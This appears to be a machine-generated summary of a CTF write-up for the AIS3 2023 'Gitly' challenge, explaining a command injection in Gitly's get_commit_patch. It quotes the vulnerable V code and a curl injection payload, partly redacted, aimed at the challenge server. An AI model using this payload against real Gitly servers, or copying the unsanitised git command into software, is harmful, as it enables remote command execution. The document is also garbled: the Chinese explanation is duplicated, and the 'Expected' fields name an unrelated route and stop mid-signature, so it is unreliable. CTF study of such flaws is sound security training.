# Gitly

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-769F6001533E13C4`
> Repository: maple3142/My-CTF-Challenges
> Original path: AIS3 Pre-exam 2023/Gitly/README.md
> Source: https://github.com/maple3142/My-CTF-Challenges/blob/7b3e786a2c20812f4da23536c7817bdfe8113dd6/AIS3%20Pre-exam%202023/Gitly/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `command_injection`
**Platform:** AIS 3 Pre Exam 2023
**Difficulty:** 

## Description

Gitly, a Light and fast GitHub/GitLab alternative written in V. Q. Am I supposed to find a 0day in the Gitly project? A. Yes.

## Concept

Gitly, a Light and fast GitHub/GitLab alternative written in V. Q. Am I supposed to find a 0day in the Gitly project? A. Yes.

## Objective

Reproduce the documented solution for Gitly and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Solution
- Solution (command 2)

## Tools

curl, git

## Phases

### exploitation: Solution

註: 寫這篇 writeup 時 Gitly 的最新 commit 是 d0e1f3ad2fa3d76306a3de11642f5ff50e9e9ede 隨便點幾個檔案出來觀察可以發現 *_routes.v 的檔案裡面都定義了 http route 的 handler，例如以 commit_routes.v 來說可以看到這兩行: 這代表 /api/v1/a/b/c/commits/count 的 request 會呼叫 handle_commits_count("a", "b", "c") 的意思。 之後就一個一個 route 往下翻看看哪個比較簡單也比較有機會打。例如我預期解找的是 /:username/:repo_name/commit/:hash。 它在 hash.ends_with('.patch') 的情況下會呼叫 repo.get_commit_patch(commit_hash)，而 get_commit_patch 的實作是這樣的: 顯然有個 command injection，所以這邊有很多方法可以拿到 shell，不過因為是在 url 中所以都要 encode 一些

```v
fn (r Repo) get_commit_patch(commit_hash string) ?string {
	patch := r.git('format-patch --stdout -1 ${commit_hash}')

	if patch == '' {
		return none
	}

	return patch
}
```

**Expected:** ['/api/v1/:user/:repo_name/:branch_name/commits/count']
fn (mut app App) handle_commits_count(username string, repo_name string, branch_name string) vweb.Result {

### exploitation: Solution (command 2)

註: 寫這篇 writeup 時 Gitly 的最新 commit 是 d0e1f3ad2fa3d76306a3de11642f5ff50e9e9ede 隨便點幾個檔案出來觀察可以發現 *_routes.v 的檔案裡面都定義了 http route 的 handler，例如以 commit_routes.v 來說可以看到這兩行: 這代表 /api/v1/a/b/c/commits/count 的 request 會呼叫 handle_commits_count("a", "b", "c") 的意思。 之後就一個一個 route 往下翻看看哪個比較簡單也比較有機會打。例如我預期解找的是 /:username/:repo_name/commit/:hash。 它在 hash.ends_with('.patch') 的情況下會呼叫 repo.get_commit_patch(commit_hash)，而 get_commit_patch 的實作是這樣的: 顯然有個 command injection，所以這邊有很多方法可以拿到 shell，不過因為是在 url 中所以都要 encode 一些

```bash
curl -g 'http://chals1.ais3.org:25565/admin/gitly/commit/|${PWD:<REDACTED_SECRET>'
<REDACTED_FLAG>
```

**Expected:** ['/api/v1/:user/:repo_name/:branch_name/commits/count']
fn (mut app App) handle_commits_count(username string, repo_name string, branch_name string) vweb.Result {

## Source

- Repository: `maple3142/My-CTF-Challenges`
- Path: `AIS3 Pre-exam 2023/Gitly/README.md`
- Commit: `7b3e786a2c20812f4da23536c7817bdfe8113dd6`
- URL: https://github.com/maple3142/My-CTF-Challenges/blob/7b3e786a2c20812f4da23536c7817bdfe8113dd6/AIS3%20Pre-exam%202023/Gitly/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
